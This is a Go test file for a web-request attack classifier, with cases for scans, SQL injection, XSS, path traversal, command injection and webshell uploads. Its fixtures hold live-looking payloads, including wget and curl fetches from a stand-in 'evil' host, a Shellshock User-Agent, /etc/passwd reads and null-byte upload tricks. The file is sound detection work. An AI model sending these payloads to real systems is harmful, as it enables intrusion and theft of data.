package weblog

import (
	"reflect"
	"testing"
)

func rq(method, path, query, ua string) Record {
	return Record{Method: method, Path: path, Query: query, UserAgent: ua}
}

func TestClassify(t *testing.T) {
	cases := []struct {
		name string
		rec  Record
		want string // expected primary attack_type ("" = no hit)
	}{
		// --- scan ---
		{"scan dotenv", rq("GET", "/.env", "", "Mozilla/5.0"), atkScan},
		{"scan wp-login", rq("GET", "/wp-login.php", "", "Mozilla/5.0"), atkScan},
		{"scan git config", rq("GET", "/.git/config", "", "Mozilla/5.0"), atkScan},
		{"scan sqlmap UA", rq("GET", "/", "", "sqlmap/1.5.2#stable"), atkScan},
		{"scan nikto UA", rq("GET", "/index.html", "", "Mozilla/5.00 (Nikto/2.1.6)"), atkScan},

		// --- sqli ---
		{"sqli union select", rq("GET", "/list", "id=1 union select 1,2,3", "Mozilla/5.0"), atkSQLi},
		{"sqli or 1=1", rq("GET", "/item", "name=x' or 1=1--", "Mozilla/5.0"), atkSQLi},
		// WLP-C1: UNION...SELECT evasions of a plain adjacency check must still fire.
		{"sqli union all select", rq("GET", "/list", "id=1 union all select 1,2,3", "Mozilla/5.0"), atkSQLi},
		{"sqli union distinct select", rq("GET", "/list", "id=1 union distinct select 1,2", "Mozilla/5.0"), atkSQLi},
		{"sqli union comment select", rq("GET", "/list", "id=1 union/**/select 1,2,3", "Mozilla/5.0"), atkSQLi},
		{"sqli union all comment select", rq("GET", "/list", "id=1 union/**/all/**/select 1", "Mozilla/5.0"), atkSQLi},
		// WLP-C1: whitespace/comment gap is required, so a hyphenated benign path
		// ("union-station" ... "select-seat") must NOT be flagged as SQLi.
		{"benign union-station select-seat not sqli", rq("GET", "/union-station/select-seat", "row=4", "Mozilla/5.0"), ""},

		// --- xss ---
		{"xss script tag", rq("GET", "/comment", "s=<script>doit()</script>", "Mozilla/5.0"), atkXSS},
		{"xss onerror", rq("GET", "/p", "u=<b onerror=steal()>", "Mozilla/5.0"), atkXSS},

		// --- lfi ---
		{"lfi traversal", rq("GET", "/dl", "file=../../etc/passwd", "Mozilla/5.0"), atkLFI},
		{"lfi php filter", rq("GET", "/x", "page=php://filter/read=convert.base64", "Mozilla/5.0"), atkLFI},
		{"lfi single-encoded", rq("GET", "/dl", "file=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "Mozilla/5.0"), atkLFI},
		{"lfi encoded slash", rq("GET", "/dl", "file=..%2fetc%2fpasswd", "Mozilla/5.0"), atkLFI},
		{"lfi double-encoded", rq("GET", "/dl", "file=%252e%252e%252fwp-config.php", "Mozilla/5.0"), atkLFI},
		// WLP-P4: triple-encoded traversal must still resolve — two decode passes
		// leave "%2e%2e%2f" (dots still encoded, no signature match); the deeper
		// bound peels the third layer to "../".
		{"lfi triple-encoded", rq("GET", "/dl", "file=%25252e%25252e%25252fetc%25252fpasswd", "Mozilla/5.0"), atkLFI},

		// --- rce ---
		{"rce semicolon id", rq("GET", "/cgi", "cmd=;id", "Mozilla/5.0"), atkRCE},
		{"rce command sub", rq("GET", "/cgi", "x=$(whoami)", "Mozilla/5.0"), atkRCE},
		{"rce encoded cat", rq("GET", "/cgi", "c=%3Bwhoami", "Mozilla/5.0"), atkRCE},
		// WLP-C2: wget/curl/chmod are RCE only with a real command argument.
		{"real wget url is rce", rq("GET", "/cgi", "cmd=wget+http://evil/x", "Mozilla/5.0"), atkRCE},
		{"real curl flag is rce", rq("GET", "/cgi", "x=curl+-O+http://evil/x", "Mozilla/5.0"), atkRCE},
		{"real chmod mode is rce", rq("GET", "/cgi", "c=chmod+777+shell", "Mozilla/5.0"), atkRCE},

		// --- WLP-C2: bare tool words in benign free text are NOT rce (was a Critical FP) ---
		{"benign curl search not rce", rq("GET", "/search", "q=curl+tutorial", "Mozilla/5.0"), ""},
		{"benign tool param not rce", rq("GET", "/dl", "tool=curl", "Mozilla/5.0"), ""},
		{"benign wget word not rce", rq("GET", "/help", "topic=wget+guide", "Mozilla/5.0"), ""},

		// --- WLP-C1: a trailing stray '%' must not shield an embedded traversal ---
		{"lfi survives trailing percent", rq("GET", "/dl", "file=%2e%2e%2fetc%2fpasswd%", "Mozilla/5.0"), atkLFI},

		// --- upload ---
		{"upload post php", rq("POST", "/upload/shell.php", "", "Mozilla/5.0"), atkUpload},
		{"upload put phtml", rq("PUT", "/media/x.phtml", "", "Mozilla/5.0"), atkUpload},
		{"upload get php is not upload", rq("GET", "/files/x.php", "", "Mozilla/5.0"), ""},

		// --- priority (highest severity wins) ---
		{"xss+rce takes rce", rq("GET", "/x", "a=<script>alert(1)</script>&b=;wget http://evil/s", "Mozilla/5.0"), atkRCE},
		{"lfi+rce takes rce", rq("GET", "/x", "cmd=;cat /etc/passwd", "Mozilla/5.0"), atkRCE},

		// --- normal traffic: no signature ---
		{"normal html", rq("GET", "/index.html", "", "Mozilla/5.0 (Windows NT 10.0)"), ""},
		{"normal search", rq("GET", "/search", "q=hello+world", "Mozilla/5.0"), ""},
		{"normal listing", rq("GET", "/products", "category=shoes&sort=price", "Mozilla/5.0"), ""},
		{"normal api", rq("GET", "/api/v1/users", "page=2&limit=20", "Mozilla/5.0"), ""},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, sev, score, matched := Classify(c.rec)
			if got != c.want {
				t.Fatalf("Classify() attackType = %q, want %q (matched=%v)", got, c.want, matched)
			}
			if c.want == "" {
				if sev != "" || score != 0 || matched != nil {
					t.Errorf("no-hit expected empty result, got sev=%q score=%d matched=%v", sev, score, matched)
				}
				return
			}
			if score <= 0 || sev == "" {
				t.Errorf("hit should have positive score and severity, got sev=%q score=%d", sev, score)
			}
			if len(matched) == 0 || matched[0] != got {
				t.Errorf("matched[0] should equal primary type, got %v", matched)
			}
		})
	}
}

// TestClassifyRCEInjectionContext locks the WLP-C3 hardening of reRCE: the
// command-substitution ($(...) / `...`) and /bin/sh alternatives now require an
// injection context, so they stop firing a Critical/95 auto-block on benign
// traffic. Every "" case matched (and auto-blocked) on the pre-fix signatures —
// a bare "$(" , a bare backtick, or a bare "/bin/(?:ba)?sh" substring — while
// every atkRCE case is a real injection that must still be caught. Reverting the
// three tightened alternatives makes exactly the "" cases fail.
func TestClassifyRCEInjectionContext(t *testing.T) {
	cases := []struct {
		name string
		rec  Record
		want string
	}{
		// --- still RCE: substitution wraps a real command / a real invocation ---
		{"dollar-paren command still rce", rq("GET", "/cgi", "x=$(whoami)", "Mozilla/5.0"), atkRCE},
		{"dollar-paren cmd with arg is rce", rq("GET", "/cgi", "x=$(cat /etc/passwd)", "Mozilla/5.0"), atkRCE},
		{"backtick command is rce", rq("GET", "/cgi", "c=\x60id\x60", "Mozilla/5.0"), atkRCE},
		{"injected bin sh is rce", rq("GET", "/cgi", "cmd=;/bin/sh", "Mozilla/5.0"), atkRCE},
		{"bin sh inside substitution is rce", rq("GET", "/cgi", "x=$(/bin/sh)", "Mozilla/5.0"), atkRCE},
		{"piped bin bash is rce", rq("GET", "/cgi", "x=|/bin/bash", "Mozilla/5.0"), atkRCE},

		// --- no longer RCE: closed-but-benign substitution / path component ---
		{"accounting dollar-paren not rce", rq("GET", "/pay", "amount=$(10)", "Mozilla/5.0"), ""},
		{"dollar-paren word not rce", rq("GET", "/tpl", "name=$(document)", "Mozilla/5.0"), ""},
		{"dangling dollar-paren not rce", rq("GET", "/tpl", "x=$(", "Mozilla/5.0"), ""},
		{"markdown backticks not rce", rq("GET", "/note", "text=\x60hello\x60", "Mozilla/5.0"), ""},
		{"lone backtick not rce", rq("GET", "/note", "q=\x60", "Mozilla/5.0"), ""},
		{"usr-bin-bash path not rce", rq("GET", "/usr/bin/bash", "", "Mozilla/5.0"), ""},
		{"bin-bash download path not rce", rq("GET", "/downloads/bin/bash.tar.gz", "", "Mozilla/5.0"), ""},
		{"docs bin sh page not rce", rq("GET", "/docs/bin/sh.html", "", "Mozilla/5.0"), ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, _, _, matched := Classify(c.rec)
			if got != c.want {
				t.Fatalf("Classify() attackType = %q, want %q (matched=%v)", got, c.want, matched)
			}
		})
	}
}

// TestClassifyUploadEvasions locks the upload-classifier hardening: the
// executable-extension set must span the PHP family beyond bare .php
// (phar/pht/php7/phtm...), and the extension boundary must treat a NUL, a space,
// and other separators as a boundary so the classic null-byte / trailing-space
// upload bypasses can no longer smuggle an executable extension past the check.
// Every "upload" case here fails on the pre-fix signatures; every "" case guards
// against over-broad matching (source-view and non-exec names must stay clear).
func TestClassifyUploadEvasions(t *testing.T) {
	cases := []struct {
		name string
		rec  Record
		want string
	}{
		// Missing executable extensions that are real PHP-execution vectors.
		{"phar upload", rq("POST", "/upload/webshell.phar", "", "Mozilla/5.0"), atkUpload},
		{"pht upload", rq("POST", "/upload/x.pht", "", "Mozilla/5.0"), atkUpload},
		{"php7 upload", rq("PUT", "/files/a.php7", "", "Mozilla/5.0"), atkUpload},
		{"phtm upload", rq("POST", "/upload/a.phtm", "", "Mozilla/5.0"), atkUpload},
		// Null-byte and trailing-space filename tricks at an upload endpoint.
		{"nullbyte upload bypass", rq("POST", "/upload/shell.php%00.jpg", "", "Mozilla/5.0"), atkUpload},
		{"space upload bypass", rq("POST", "/upload/shell.php%20.jpg", "", "Mozilla/5.0"), atkUpload},
		// Path-info trick was already covered; it must still hold after the change.
		{"pathinfo upload still works", rq("POST", "/upload/x.php/.jpg", "", "Mozilla/5.0"), atkUpload},
		// Guards against over-broad matching: .phps is source-view (not executed),
		// and a php-substring is not a php extension.
		{"phps source not upload", rq("POST", "/upload/view.phps", "", "Mozilla/5.0"), ""},
		{"php-substring not upload", rq("POST", "/upload/readme.phpdoc", "", "Mozilla/5.0"), ""},
		{"benign image not upload", rq("POST", "/upload/photo.jpg", "", "Mozilla/5.0"), ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, _, _, matched := Classify(c.rec)
			if got != c.want {
				t.Fatalf("Classify() attackType = %q, want %q (matched=%v)", got, c.want, matched)
			}
		})
	}
}

// rqhr builds a Record with an explicit User-Agent and Referer, for the
// header-scanning cases below.
func rqhr(method, path, query, ua, referer string) Record {
	return Record{Method: method, Path: path, Query: query, UserAgent: ua, Referer: referer}
}

// TestClassifyHeaderPayloads locks the header-scanning fix (WLP-C4): attack
// payloads delivered in the User-Agent or Referer header must be classified, not
// only payloads in the request target. Every attack case here produced NO event
// before the fix (headers were matched only against the scanner-UA list);
// reverting the UA/Referer folding in Classify makes exactly these cases fail,
// while the benign case guards against over-broad header matching.
func TestClassifyHeaderPayloads(t *testing.T) {
	cases := []struct {
		name string
		rec  Record
		want string
	}{
		// Shellshock: the entire RCE payload rides the User-Agent, path is benign.
		{"shellshock in user-agent is rce",
			rqhr("GET", "/cgi-bin/status", "", "() { :;}; /bin/bash -c id", ""), atkRCE},
		// SQLi carried in the User-Agent (sqlmap-style tamper).
		{"sqli in user-agent",
			rqhr("GET", "/", "", "Mozilla/5.0' UNION SELECT password FROM users-- -", ""), atkSQLi},
		// XSS payload smuggled through the Referer header.
		{"xss in referer",
			rqhr("GET", "/", "", "Mozilla/5.0", "http://x/?q=<script>alert(1)</script>"), atkXSS},
		// LFI traversal in the Referer.
		{"lfi in referer",
			rqhr("GET", "/", "", "Mozilla/5.0", "http://x/view?file=../../etc/passwd"), atkLFI},
		// A wholly benign browser UA + a normal referer must NOT be flagged.
		{"benign ua and referer not flagged",
			rqhr("GET", "/index.html", "", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "https://google.com/search?q=shoes"), ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, _, _, matched := Classify(c.rec)
			if got != c.want {
				t.Fatalf("Classify() attackType = %q, want %q (matched=%v)", got, c.want, matched)
			}
		})
	}
}

// TestClassifyRCESeparatorAndAssignment locks two reRCE refinements (WLP-C4):
//   - a CR/LF is a valid shell command separator, so "%0aid" (a newline before the
//     command) is RCE just like ";id" — anchoring on a literal ';' let it evade;
//   - a command token immediately followed by '=' is a parameter/variable
//     assignment, not an invocation, so ";id=42" (a matrix parameter or a
//     ';'-separated query) must NOT trip the Critical/95 auto-block.
//
// Reverting the separator class makes the %0a/%0d cases fail; reverting the
// '=' exclusion makes the assignment cases wrongly classify as rce.
func TestClassifyRCESeparatorAndAssignment(t *testing.T) {
	cases := []struct {
		name string
		rec  Record
		want string
	}{
		// Newline (%0a) / CR (%0d) command separators are RCE.
		{"newline separator id is rce", rq("GET", "/cgi-bin/ping", "ip=127.0.0.1%0aid", "Mozilla/5.0"), atkRCE},
		{"cr separator whoami is rce", rq("GET", "/cgi-bin/ping", "ip=127.0.0.1%0dwhoami", "Mozilla/5.0"), atkRCE},
		// A command token followed by '=' is an assignment, not an invocation.
		{"semicolon id assignment not rce", rq("GET", "/api/orders", "a=1;id=42", "Mozilla/5.0"), ""},
		{"semicolon ls assignment not rce", rq("GET", "/list", "x=1;ls=foo", "Mozilla/5.0"), ""},
		// A real ';'-separated injection (no '=' after the command) still fires.
		{"semicolon id injection still rce", rq("GET", "/cgi", "x=1;id;", "Mozilla/5.0"), atkRCE},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, _, _, matched := Classify(c.rec)
			if got != c.want {
				t.Fatalf("Classify() attackType = %q, want %q (matched=%v)", got, c.want, matched)
			}
		})
	}
}

func TestClassifyMatchedOrdering(t *testing.T) {
	// A payload that trips both rce and lfi must report both, rce first.
	_, _, _, matched := Classify(rq("GET", "/x", "cmd=;cat /etc/passwd", "Mozilla/5.0"))
	if !reflect.DeepEqual(matched, []string{atkRCE, atkLFI}) {
		t.Errorf("matched = %v, want [rce lfi]", matched)
	}
}

func TestDecodeDoubleEncoding(t *testing.T) {
	cases := map[string]string{
		"%2e%2e%2f":       "../",
		"%252e%252e%252f": "../",
		"..%2f":           "../",
		"plain":           "plain",
		// WLP-P4: three and four encoding layers both resolve to "../" — the loop
		// runs up to maxDecodePasses (4) and stops early once a pass is a no-op.
		"%25252e%25252e%25252f":       "../",
		"%2525252e%2525252e%2525252f": "../",
		// WLP-C1: strict decode fails on the trailing lone '%', so the tolerant
		// fallback decodes every valid %XX and leaves the stray '%' literal
		// instead of returning the whole string still-encoded.
		"%2e%2e%2f%": "../%",
		// An invalid escape (non-hex) passes through untouched, not dropped.
		"%zz": "%zz",
	}
	for in, want := range cases {
		if got := decode(in); got != want {
			t.Errorf("decode(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSensitivePath(t *testing.T) {
	if !sensitivePath(Record{Path: "/.env"}) {
		t.Error("/.env should be sensitive")
	}
	// Encoded sensitive path is decoded before matching: %2Fwp-admin -> /wp-admin.
	if !sensitivePath(Record{Path: "/foo%2Fwp-admin"}) {
		t.Error("encoded /wp-admin should be sensitive after decode")
	}
	if sensitivePath(Record{Path: "/index.html"}) {
		t.Error("/index.html should not be sensitive")
	}
}
